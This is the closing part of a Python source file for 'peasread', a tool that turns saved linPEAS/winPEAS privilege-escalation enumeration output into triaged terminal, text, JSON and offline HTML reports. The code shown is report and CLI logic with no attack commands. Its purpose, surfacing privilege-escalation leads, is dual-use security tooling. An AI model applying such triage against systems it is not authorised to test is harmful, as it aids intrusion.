    warn = ''.join('<p class="warn">%s</p>' % html.escape(w) for w in meta['warnings'])
    page = TEMPLATE.format(
        title=html.escape('peasread - ' + meta['name_in']),
        file=html.escape(meta['input']), tool=html.escape(meta['tool']),
        fmt=html.escape(meta['format']), enc=html.escape(meta['encoding']),
        sections=meta['sections'], lines=meta['lines'], ncrit=len(crit), nred=len(red),
        warn=warn, first='\n'.join(first), kern=kern, top='\n'.join(top), body='\n'.join(body), version=__version__)
    with open(dest, 'w', encoding='utf-8') as f:
        f.write(page)


TEMPLATE = """<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{title}</title>
<style>
:root{{--bg:#0e1015;--card:#161a22;--line:#262c38;--fg:#d7dbe2;--mut:#8a93a3;--y:#ffe14d;--yr:#a40000}}
*{{box-sizing:border-box}}
body{{margin:0;background:var(--bg);color:var(--fg);font:14px/1.5 system-ui,sans-serif;padding:16px 20px 60px}}
h1{{font-size:20px;margin:0 0 4px}} h2{{font-size:15px;margin:18px 0 8px}}
.meta{{color:var(--mut);font-size:12.5px}}
.warn{{background:#3a2a10;border:1px solid #7a5a1a;color:#ffd99a;padding:8px 10px;border-radius:6px;margin:8px 0}}
.bar{{position:sticky;top:0;z-index:2;background:var(--bg);padding:10px 0;display:flex;flex-wrap:wrap;gap:8px;align-items:center;border-bottom:1px solid var(--line)}}
.bar input{{flex:1 1 260px;min-width:0;background:var(--card);color:var(--fg);border:1px solid var(--line);border-radius:6px;padding:6px 10px;font:inherit}}
.bar button{{background:var(--card);color:var(--fg);border:1px solid var(--line);border-radius:6px;padding:6px 10px;cursor:pointer;font:inherit}}
.top ol{{margin:0;padding-left:22px}} .top li{{margin:6px 0}}
.path{{color:var(--mut);font-size:12.5px}} .find,.ln{{font:12.5px/1.45 ui-monospace,Menlo,Consolas,monospace}}
details{{border:1px solid var(--line);border-radius:6px;margin:6px 0;background:var(--card)}}
details details{{margin:6px 0 6px 10px;background:transparent}}
summary{{cursor:pointer;padding:6px 10px;font-weight:600}}
.bd{{padding:2px 10px 8px}}
.ln{{white-space:pre-wrap;word-break:break-word;padding:1px 0}}
.ln.hit{{background:rgba(255,80,80,.06)}}
.tag{{display:inline-block;font:700 10.5px/1 system-ui;padding:3px 6px;border-radius:9px;margin:0 6px 0 4px;vertical-align:1px}}
.t95{{background:var(--y);color:var(--yr)}} .tred{{background:#5c1f1f;color:#ffb4b4}}
.crit{{background:var(--y);color:var(--yr);font-weight:700}}
.red{{color:#ff5f5f}} .green{{color:#5fd37a}} .yellow{{color:#ffd166}} .blue{{color:#6ea8ff}}
.magenta{{color:#e27ad6}} .cyan{{color:#4fd6e0}} .grey,.white{{color:#c9ced6}} .dark{{color:#6b7380}}
.infos{{margin-top:6px;font-size:12px}} .infos a{{color:var(--mut)}}
.first{{border:1px solid #6b4fb3;border-radius:8px;padding:4px 14px 10px;margin:14px 0;background:#17142a}}
.first li{{margin:8px 0}} .nxt{{color:#b9a6ff;font-size:12.5px;margin-top:2px}} .kern{{color:var(--mut);font-size:12.5px;margin:6px 0}}
.gone{{display:none!important}}
footer{{margin-top:24px;color:var(--mut);font-size:12px}}
</style></head><body>
<h1>peasread report</h1>
<div class="meta">{file} &middot; {tool} &middot; {fmt} &middot; {enc} &middot; {sections} sections &middot; {lines} lines &middot; {ncrit}&times;95% &middot; {nred}&times;RED</div>
{warn}
<div class="bar">
<input id="q" type="search" placeholder="Filter lines - password, writable, sudo, SeImpersonate&hellip;" aria-label="Filter lines">
<button data-a="hits">Findings only</button><button data-a="open">Expand all</button><button data-a="close">Collapse all</button>
</div>
<section class="first"><h2>Check these first</h2><ol>
{first}
</ol>{kern}</section>
<section class="top"><h2>Everything PEAS coloured</h2><ol>
{top}
</ol></section>
<h2>Full output</h2>
<main>
{body}
</main>
<footer>peasread {version} &middot; offline report, no external resources</footer>
<script>
(function(){{
var D=document,lines=[].slice.call(D.querySelectorAll('.ln')),dets=[].slice.call(D.querySelectorAll('main details'));
function up(el){{for(var p=el.parentElement;p;p=p.parentElement)if(p.tagName==='DETAILS')p.open=true}}
function show(fn){{dets.forEach(function(d){{d.classList.remove('gone')}});
 lines.forEach(function(l){{var ok=fn(l);l.classList.toggle('gone',!ok);if(ok)up(l)}});
 dets.slice().reverse().forEach(function(d){{var any=d.querySelector('.ln:not(.gone)');if(!any)d.classList.add('gone')}})}}
function reset(){{lines.forEach(function(l){{l.classList.remove('gone')}});dets.forEach(function(d){{d.classList.remove('gone')}})}}
var q=D.getElementById('q'),hitsOnly=false;
q.addEventListener('input',function(){{var v=q.value.toLowerCase().trim();hitsOnly=false;
 if(!v){{reset();return}} show(function(l){{return l.textContent.toLowerCase().indexOf(v)>-1}})}});
D.querySelector('.bar').addEventListener('click',function(e){{var a=e.target.getAttribute('data-a');if(!a)return;
 if(a==='open')dets.forEach(function(d){{d.open=true}});
 if(a==='close')dets.forEach(function(d){{d.open=false}});
 if(a==='hits'){{hitsOnly=!hitsOnly;q.value='';if(hitsOnly)show(function(l){{return l.classList.contains('hit')}});else reset()}}}});
[].forEach.call(D.querySelectorAll('.top a'),function(a){{a.addEventListener('click',function(){{
 var t=D.getElementById(a.getAttribute('href').slice(1));if(t){{t.open=true;up(t)}}}})}});
}})();
</script>
</body></html>
"""


# --------------------------------------------------------------------- CLI
def _c(code, s, on):
    return '\x1b[%sm%s\x1b[0m' % (code, s) if on else s


def main(argv=None):
    ap = argparse.ArgumentParser(
        prog='peasread',
        description='Read linPEAS / winPEAS output: triage first, then clean text, JSON and an offline HTML report.')
    ap.add_argument('capture', help='saved PEAS output (any encoding)')
    ap.add_argument('-o', '--outdir', help='where to write reports (default: next to the capture)')
    ap.add_argument('--top', type=int, default=0, help='also print this many [RED] lines (default 0: only the count per section)')
    ap.add_argument('--no-text', action='store_true', help="don't write .clean.txt")
    ap.add_argument('--no-json', action='store_true', help="don't write .json")
    ap.add_argument('--no-html', action='store_true', help="don't write .html")
    ap.add_argument('-q', '--quiet', action='store_true', help='only print the files written')
    ap.add_argument('-V', '--version', action='version', version='peasread ' + __version__)
    a = ap.parse_args(argv)

    try:
        text, encoding = read_text(a.capture)
    except OSError as e:
        print('peasread: %s' % e, file=sys.stderr)
        return 1
    text, restored = restore_lost_escapes(text)
    tree, stats = parse(text)
    crit, red = triage(tree, stats)
    leads, cve, notes = find_leads(tree)

    outdir = a.outdir or os.path.dirname(os.path.abspath(a.capture))
    os.makedirs(outdir, exist_ok=True)
    stem = os.path.splitext(os.path.basename(a.capture))[0]
    base = os.path.join(outdir, stem)
    meta = {
        'input': a.capture, 'name_in': os.path.basename(a.capture),
        'name': stem + '.clean.txt', 'tool': detect_tool(text),
        'format': describe_format(stats), 'encoding': encoding,
        'sections': count_sections(tree.root), 'lines': stats['lines'],
        'colored': stats['colored'], 'warnings': warnings_for(stats, restored),
        'leads': leads, 'cve': cve, 'notes': notes,
    }
    written = []
    src = os.path.abspath(a.capture)
    if not a.no_text:
        p = base + '.clean.txt'
        if os.path.abspath(p) != src:
            write_text(p, meta, tree, crit, red)
            written.append((p, 'read / grep it'))
    if not a.no_json:
        p = base + '.json'
        if os.path.abspath(p) != src:
            with open(p, 'w', encoding='utf-8') as f:
                json.dump(tree.root, f, ensure_ascii=False)
            written.append((p, 'upstream schema - official json2html still renders it'))
    if not a.no_html:
        p = base + '.html'
        if os.path.abspath(p) != src:
            write_html(p, meta, tree, crit, red)
            written.append((p, 'offline report - xdg-open it'))

    if a.quiet:
        for p, _ in written:
            print(p)
        return 0

    on = sys.stdout.isatty() and 'NO_COLOR' not in os.environ
    print('%s %s' % (_c('1', 'peasread ' + __version__, on), a.capture))
    print('  tool      %s' % meta['tool'])
    print('  format    %s' % meta['format'])
    print('  encoding  %s' % encoding)
    print('  parsed    %d sections, %d lines, %d coloured' % (meta['sections'], stats['lines'], stats['colored']))
    for w in meta['warnings']:
        print(_c('1;33', '  !! ' + w, on))
    print()
    print(_c('1;35', ' CHECK THESE FIRST', on))
    style = {'head': ('1', '  '), 'ev': ('0', '        '), 'more': ('2', '        '),
             'next': ('35', '      next: '), 'note': ('33', '  note: '),
             'khead': ('1', '\n  '), 'ktest': ('31', '      '), 'kver': ('2', '      ')}
    for kind, text in lead_lines(leads, cve, notes):
        code, lead_in = style[kind]
        print(lead_in + _c(code, text, on))
    other, per_section = leftovers(crit, red)
    if other:
        print()
        print(_c('1', ' OTHER LINES PEAS MARKED 95%', on))
        for path, e in other:
            t = e['clean_text'].strip()
            print('  %s %s' % (_c('1;31;103', '[95%]', on), _c('2', fmt_path(path), on)))
            print('        %s' % (t if len(t) <= 150 else t[:147] + '...'))
    if red:
        print()
        print(_c('1', ' [RED] LINES BY SECTION', on) + _c('2', '   %d in total, most are noise' % len(red), on))
        for name, n in per_section[:10]:
            print('  %4d  %s' % (n, name))
        if len(per_section) > 10:
            print(_c('2', '        +%d more sections' % (len(per_section) - 10), on))
        for path, e in red[:max(a.top, 0)]:
            print('  %s %s' % (_c('1;31', '[RED]', on), _c('2', fmt_path(path), on)))
            print('        %s' % e['clean_text'].strip())
        hint = "grep -F '[RED]' %s" % meta['name'] if not a.no_text else 'the HTML report'
        print(_c('2', '  read them: %s   or  --top 50' % hint, on))
    if not crit and not red and not stats['colored']:
        print(_c('2', '  no colour codes in this capture: the checks above still ran, the PEAS colour triage did not', on))
    if written:
        print()
        print(_c('1', ' WROTE', on))
        for p, why in written:
            print('  %-40s %s' % (p, _c('2', why, on)))
    return 0


if __name__ == '__main__':
    sys.exit(main())
